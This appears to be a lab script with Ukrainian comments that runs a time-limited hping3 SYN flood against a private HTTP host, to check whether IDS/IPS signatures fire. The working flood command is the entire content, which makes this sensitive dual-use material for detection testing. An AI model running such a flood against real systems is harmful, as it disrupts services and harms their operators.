#!/usr/bin/env bash
# Виконати на attacker. Обмежена за часом імітація SYN-flood на HTTP-порт цілі
# (лише для перевірки спрацювання сигнатур IDS/IPS — не "на зриття" сервісу).
set -euo pipefail
TARGET=10.70.2.20
PORT=80
DURATION="${1:-20}"   # секунд

echo "SYN-flood на $TARGET:$PORT протягом ${DURATION}с (швидкість ~1000/с, -i u1000)"
# Без --rand-source: підмінені джерела відкидаються суворим reverse-path filtering
# на monitor (маршрут до джерела невідомий), тому атака йде з реальної IP attacker.
sudo timeout "$DURATION" hping3 -S -p "$PORT" -i u1000 "$TARGET" || true
echo "Завершено."
